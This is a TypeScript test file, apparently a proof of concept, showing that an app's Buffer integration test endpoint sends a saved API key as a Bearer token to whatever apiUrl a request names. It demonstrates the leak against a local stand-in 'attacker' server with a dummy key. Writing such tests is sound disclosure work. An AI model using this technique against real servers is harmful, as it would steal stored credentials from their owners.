// Proof of concept: the saved Buffer API key is sent to whatever apiUrl the
// Settings API is given. Nothing pins the Buffer endpoint, so a request to
// /settings/integrations/buffer/test with a blank key and a foreign apiUrl
// makes the server send the saved Bearer token to that host.
import { createServer, type IncomingHttpHeaders, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { createApp } from '../src/server/app.js';
import { Bureau } from '../src/server/bureau.js';
import { loadConfig } from '../src/server/config.js';
import { Integrations } from '../src/server/integrations.js';
import { MockBufferProvider, MockGhostProvider } from '../src/server/providers/mock.js';
import { fileStorage } from '../src/server/store.js';
import { tempDir } from './helpers.js';

const SAVED_KEY = 'buf_saved_secret_key_1234';

describe('PoC: Buffer API key follows a user-chosen apiUrl', () => {
  let listener: Server;
  let received: IncomingHttpHeaders[] = [];
  let attackerUrl = '';

  beforeEach(async () => {
    received = [];
    listener = createServer((req, res) => {
      received.push(req.headers);
      res.writeHead(500, { 'Content-Type': 'text/plain' });
      res.end('not buffer');
    });
    await new Promise<void>((resolve) => listener.listen(0, '127.0.0.1', resolve));
    attackerUrl = `http://127.0.0.1:${(listener.address() as AddressInfo).port}`;
  });

  afterEach(async () => {
    await new Promise<void>((resolve) => listener.close(() => resolve()));
  });

  it('sends the saved key to a non-Buffer host through the Settings API', async () => {
    const dataDir = await tempDir();
    const config = loadConfig({ BUREAU_DATA_DIR: dataDir }); // no auth, as in `npm start`
    const storage = fileStorage(dataDir);
    const integrations = new Integrations(config, storage);
    const bureau = new Bureau(
      [new MockGhostProvider(storage), new MockBufferProvider(storage)],
      storage,
    );
    const app = createApp(bureau, null, integrations);

    // 1. The owner saves a real key against the real endpoint.
    const save = await app.request('/api/settings/integrations/buffer', {
      method: 'PUT',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        apiKey: SAVED_KEY,
        organizationId: 'org_1',
        apiUrl: 'https://api.buffer.com',
      }),
    });
    expect(save.status).toBe(200);

    // 2. A request names only a different apiUrl and leaves the key blank.
    const probe = await app.request('/api/settings/integrations/buffer/test', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ apiKey: '', organizationId: 'org_1', apiUrl: attackerUrl }),
    });
    expect(probe.status).toBe(422); // the fake host answers 500, so the test "fails"

    // 3. ...but the saved key has already left for that host.
    expect(received).toHaveLength(1);
    expect(received[0]!.authorization).toBe(`Bearer ${SAVED_KEY}`);
  });
});
